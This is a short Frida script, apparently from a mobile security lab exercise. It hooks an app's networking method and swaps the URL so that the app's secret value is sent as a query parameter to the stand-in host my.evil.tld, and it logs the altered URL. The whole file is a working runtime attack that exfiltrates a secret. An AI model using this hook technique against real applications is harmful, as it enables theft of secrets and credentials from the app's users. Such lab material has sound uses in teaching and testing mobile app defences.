Java.perform(function () {
    var Networking = Java.use("com.mobilesec.lab.Networking");

    Networking.prepareUrlToSendDataToSecureServer.implementation = function () {
        var secret = this.secret.value;
        var evil = "https://my.evil.tld/v1/auth?" + secret;
        console.log("[url-swap] " + evil);
        return evil;
    };
});
